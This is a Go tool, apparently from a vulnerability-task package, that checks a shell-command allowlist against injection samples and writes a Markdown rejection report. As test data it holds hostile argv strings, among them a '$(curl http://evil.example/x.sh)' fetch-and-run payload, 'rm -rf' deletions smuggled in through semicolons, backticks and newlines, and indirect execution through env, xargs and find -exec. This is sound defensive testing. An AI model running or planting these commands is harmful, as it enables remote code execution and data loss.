// Command rejectlist 用真实的 ArgvScreen 跑一遍事故样本，
// 把 basename 查表结论、五条元字符参数的命中下标、env/xargs 拒绝理由
// 生成为 Markdown 拒绝样本清单。任何断言失败都会以非零状态退出。
package main

import (
	"errors"
	"fmt"
	"os"
	"strings"

	task "gsb/batch55-go-vuln-06"
)

// metaChars 与 task.ArgvScreen 的裁决元字符集合保持一致（仅用于报告展示命中字符）。
const metaChars = ";|&$`\n\r"

type metaSample struct {
	Title   string
	Argv    []string
	WantIdx int
	Note    string
}

type indirectSample struct {
	Title  string
	Argv   []string
	Reason string
}

func main() {
	screen := task.NewScreen(task.Policy{})
	must(screen.RegisterCommand("git", task.Spec{}))
	must(screen.RegisterCommand("go", task.Spec{}))
	must(screen.RegisterCommand("tar", task.Spec{}))

	var b strings.Builder
	b.WriteString("# 拒绝样本清单：batch55-go-vuln-06 `ArgvScreen`\n\n")
	b.WriteString("事故原型：发布脚本把提交信息原样拼进 shell 命令行，提交信息中只有一个分号和一条删除命令，")
	b.WriteString("却在提交之后额外执行了删除命令、清空产物目录。本清单由 `cmd/rejectlist` 调用真实实现生成，")
	b.WriteString("可在模块根目录执行 `go run ./cmd/rejectlist` 复现；白名单闭集仅登记 `git`、`go`、`tar`。\n\n")

	writeBasenameTable(&b, screen)
	writeMetaTable(&b, screen)
	writeIndirectTable(&b, screen)

	stats := screen.Stats()
	fmt.Fprintf(&b, "## 4. 计数核对\n\n")
	fmt.Fprintf(&b, "本次生成过程中同一个 `ArgvScreen` 累计 `Stats() = %+v`；\n", stats)
	fmt.Fprintf(&b, "每次 `Check` 整次累加一次 `Checks`，并恰好计入 `Allowed` 或 `Denied` 之一，")
	fmt.Fprintf(&b, "因此 `Checks == Allowed + Denied`（本次为 `%d == %d + %d`）。\n",
		stats.Checks, stats.Allowed, stats.Denied)
	if stats.Checks != stats.Allowed+stats.Denied {
		fail("stats invariant broken: %+v", stats)
	}

	fmt.Print(b.String())
}

func writeBasenameTable(b *strings.Builder, screen *task.ArgvScreen) {
	fmt.Fprintln(b, "## 1. basename 归一后的查表结论")
	fmt.Fprintln(b)
	fmt.Fprintln(b, "`Normalize` 去首尾空白后按最后一个 `/` 取 basename；`./sh`、`/bin/sh`、`sh` 归一同键 `sh`。")
	fmt.Fprintln(b, "下表的 `Check 裁决` 直接来自 `screen.Check([]string{exe})`。")
	fmt.Fprintln(b)
	fmt.Fprintln(b, "| 原始可执行名 | Normalize 结果 | Allowed | Check 错误 | Verdict.Normalized | Index |")
	fmt.Fprintln(b, "| --- | --- | --- | --- | --- | ---: |")

	exes := []string{
		"git", "/usr/bin/git", "./git",
		"go", "/usr/local/go/bin/go",
		"tar", "/bin/tar",
		"sh", "/bin/sh", "./sh",
		"env", "/usr/bin/env",
		"xargs", "/usr/bin/xargs",
		"find", "/usr/bin/find",
		"", "/bin/", ".", "..", "evil\x00sh",
	}
	for _, exe := range exes {
		normalized, normalizeErr := screen.Normalize(exe)
		allowed := screen.Allowed(exe)
		verdict, checkErr := screen.Check([]string{exe})
		if normalizeErr != nil && !errors.Is(checkErr, task.ErrInvalidInput) {
			fail("exe %q: normalize err %v but check err %v", exe, normalizeErr, checkErr)
		}
		fmt.Fprintf(b, "| `%s` | `%s` | %s | `%s` | `%s` | %d |\n",
			quote(exe), quote(normalized), yesNo(allowed), errorLabel(checkErr),
			quote(verdict.Normalized), verdict.Index)
	}
	fmt.Fprintln(b)
	fmt.Fprintln(b, "结论：`git`/`go`/`tar` 的各种路径写法归一后命中闭集；`sh` 的三种写法同键且均未登记，")
	fmt.Fprintln(b, "一律 `ErrCommandNotAllowed`；`env`、`xargs`、`find` 及其绝对路径同样查表未命中；")
	fmt.Fprintln(b, "空串、含 NUL、以 `/` 结尾、basename 只剩 `.` 或 `..` 均由 `Normalize` 判为 `ErrInvalidInput`。")
	fmt.Fprintln(b)
}

func writeMetaTable(b *strings.Builder, screen *task.ArgvScreen) {
	fmt.Fprintln(b, "## 2. 五条带元字符的参数与命中下标")
	fmt.Fprintln(b)
	fmt.Fprintln(b, "每条样本单独发起一次 `Check`（可执行名均为已登记的 `git`），")
	fmt.Fprintln(b, "裁决均为 `ErrShellMetachar`，`Verdict.Index` 指向第一个命中的参数下标；")
	fmt.Fprintln(b, "不转义、不替换、不放行。五条样本合计覆盖分号、`&`、竖线、美元符、反引号、换行、回车七类字符。")
	fmt.Fprintln(b)
	fmt.Fprintln(b, "| # | 样本 argv（原样） | 命中元字符 | 出错位置 | Verdict.Index | 裁决 |")
	fmt.Fprintln(b, "| ---: | --- | --- | --- | ---: | --- |")

	samples := []metaSample{
		{
			Title:   "事故原型：提交信息里的分号 + 删除命令",
			Argv:    []string{"git", "commit", "-m", "chore: fix pipeline; rm -rf artifacts"},
			WantIdx: 3,
			Note:    ";",
		},
		{
			Title:   "`&` 连接/后台符",
			Argv:    []string{"git", "push", "origin", "main", "--force", "build & deploy"},
			WantIdx: 5,
			Note:    "&",
		},
		{
			Title:   "竖线管道 + 美元命令替换",
			Argv:    []string{"git", "log", "--oneline", "HEAD | $(curl http://evil.example/x.sh)"},
			WantIdx: 3,
			Note:    "|, $",
		},
		{
			Title:   "反引号命令替换",
			Argv:    []string{"git", "diff", "--", "README.md", "`rm -rf artifacts`"},
			WantIdx: 4,
			Note:    "`",
		},
		{
			Title:   "换行/回车注入",
			Argv:    []string{"git", "tag", "v1.0", "-m", "release note\nrm -rf artifacts\r"},
			WantIdx: 4,
			Note:    "\\n, \\r",
		},
	}

	for i, sample := range samples {
		verdict, err := screen.Check(sample.Argv)
		if !errors.Is(err, task.ErrShellMetachar) {
			fail("meta sample %d: want ErrShellMetachar, got %v (verdict %+v)", i+1, err, verdict)
		}
		if verdict.Index != sample.WantIdx {
			fail("meta sample %d: want index %d, got %d", i+1, sample.WantIdx, verdict.Index)
		}
		if verdict.Normalized != "git" {
			fail("meta sample %d: want normalized git, got %q", i+1, verdict.Normalized)
		}
		hit := metaLabels(sample.Argv[sample.WantIdx])
		fmt.Fprintf(b, "| %d | %s | %s | `argv[%d]` | %d | `ErrShellMetachar`（%s） |\n",
			i+1, mdCode(formatArgv(sample.Argv)), hit, sample.WantIdx, verdict.Index, sample.Title)
	}
	fmt.Fprintln(b)

	combo := []string{"git", "commit", "-m", "first;bad", "second|bad"}
	comboVerdict, comboErr := screen.Check(combo)
	if !errors.Is(comboErr, task.ErrShellMetachar) || comboVerdict.Index != 3 {
		fail("first-hit combo: want ShellMetachar/3, got %v/%+v", comboErr, comboVerdict)
	}
	fmt.Fprintf(b, "多命中顺序核对：%s 同时在 `argv[3]`（`;`）与 `argv[4]`（`|`）含元字符，",
		mdCode(formatArgv(combo)))
	fmt.Fprintf(b, "Check 只返回第一个命中下标 `Index=%d`。\n\n", comboVerdict.Index)
}

func writeIndirectTable(b *strings.Builder, screen *task.ArgvScreen) {
	fmt.Fprintln(b, "## 3. env 与 xargs 间接执行请求的拒绝理由")
	fmt.Fprintln(b)
	fmt.Fprintln(b, "白名单是闭集：裁决只看归一后的 `argv[0]` 是否登记，不解析后续参数，")
	fmt.Fprintln(b, "也不因为后续出现 `git`/`rm` 等可执行名而放行。")
	fmt.Fprintln(b)
	fmt.Fprintln(b, "| 请求 argv | 归一化 exe | Verdict.Index | 裁决 | 拒绝理由 |")
	fmt.Fprintln(b, "| --- | --- | ---: | --- | --- |")

	samples := []indirectSample{
		{
			Title: "env",
			Argv:  []string{"env", "GIT_AUTHOR_NAME=attacker", "git", "commit", "-m", "please build"},
			Reason: "`env` 是间接执行者：它设置环境变量后会启动参数中指定的任意程序（这里后面跟着 `git`）。" +
				"`env` 未在白名单闭集登记，`Normalize(\"env\") == \"env\"` 查表未命中，返回 `ErrCommandNotAllowed`；" +
				"屏幕不会穿透 `env` 去裁决它后面的 `git`，因此请求在进程启动前被拒绝。",
		},
		{
			Title: "xargs",
			Argv:  []string{"xargs", "rm", "-rf", "artifacts"},
			Reason: "`xargs` 是间接执行者：它从标准输入或参数拼装命令行并启动任意程序（本样本后续直接是 `rm -rf artifacts`）。" +
				"`xargs` 未登记，归一化键 `xargs` 不在闭集，返回 `ErrCommandNotAllowed`；" +
				"后续的 `rm` 既不在白名单、也不构成放行依据，整条请求被拒绝。",
		},
		{
			Title: "find -exec（附带核对）",
			Argv:  []string{"find", ".", "-name", "*.tmp", "-exec", "rm", "-rf", "{}", ";"},
			Reason: "`find -exec` 同样是间接执行通道，`find` 未登记即 `ErrCommandNotAllowed`；" +
				"即使末尾参数含分号，也先在 `argv[0]` 查表阶段被拒，不会进入参数元字符扫描。",
		},
	}

	for _, sample := range samples {
		verdict, err := screen.Check(sample.Argv)
		if !errors.Is(err, task.ErrCommandNotAllowed) {
			fail("indirect %s: want ErrCommandNotAllowed, got %v (%+v)", sample.Title, err, verdict)
		}
		wantNorm := sample.Title
		if sample.Title == "find -exec（附带核对）" {
			wantNorm = "find"
		}
		if verdict.Normalized != wantNorm || verdict.Index != 0 {
			fail("indirect %s: want normalized %s/index 0, got %q/%d",
				sample.Title, wantNorm, verdict.Normalized, verdict.Index)
		}
		fmt.Fprintf(b, "| `%s` | `%s` | %d | `ErrCommandNotAllowed` | %s |\n",
			formatArgv(sample.Argv), verdict.Normalized, verdict.Index, sample.Reason)
	}
	fmt.Fprintln(b)
}

func metaLabels(arg string) string {
	var labels []string
	for _, r := range metaChars {
		if strings.ContainsRune(arg, r) {
			labels = append(labels, metaLabel(r))
		}
	}
	return strings.Join(labels, "、")
}

func metaLabel(r rune) string {
	switch r {
	case ';':
		return "`;` 分号"
	case '&':
		return "`&`"
	case '|':
		return "`|` 竖线"
	case '$':
		return "`$` 美元符"
	case '`':
		return "`` ` `` 反引号"
	case '\n':
		return "`\\n` 换行"
	case '\r':
		return "`\\r` 回车"
	default:
		return "`" + string(r) + "`"
	}
}

func formatArgv(argv []string) string {
	parts := make([]string, len(argv))
	for i, arg := range argv {
		parts[i] = quote(arg)
	}
	return "[" + strings.Join(parts, ", ") + "]"
}

// mdCode 用比内容中最长反引号串更长的围栏包裹代码，避免内容自带反引号时截断代码跨度。
func mdCode(text string) string {
	longest := 0
	current := 0
	for _, r := range text {
		if r == '`' {
			current++
			if current > longest {
				longest = current
			}
		} else {
			current = 0
		}
	}
	fence := strings.Repeat("`", longest+1)
	return fence + text + fence
}

func quote(s string) string {
	return fmt.Sprintf("%q", s)
}

func yesNo(ok bool) string {
	if ok {
		return "`true`（命中）"
	}
	return "`false`（未命中）"
}

func errorLabel(err error) string {
	switch {
	case err == nil:
		return "放行 (nil)"
	case errors.Is(err, task.ErrInvalidInput):
		return "ErrInvalidInput"
	case errors.Is(err, task.ErrCommandNotAllowed):
		return "ErrCommandNotAllowed"
	case errors.Is(err, task.ErrShellMetachar):
		return "ErrShellMetachar"
	case errors.Is(err, task.ErrArgQuota):
		return "ErrArgQuota"
	case errors.Is(err, task.ErrDuplicateCommand):
		return "ErrDuplicateCommand"
	case errors.Is(err, task.ErrStateMismatch):
		return "ErrStateMismatch"
	default:
		return err.Error()
	}
}

func must(err error) {
	if err != nil {
		fail("setup: %v", err)
	}
}

func fail(format string, args ...any) {
	fmt.Fprintf(os.Stderr, "rejectlist assertion failed: "+format+"\n", args...)
	os.Exit(1)
}
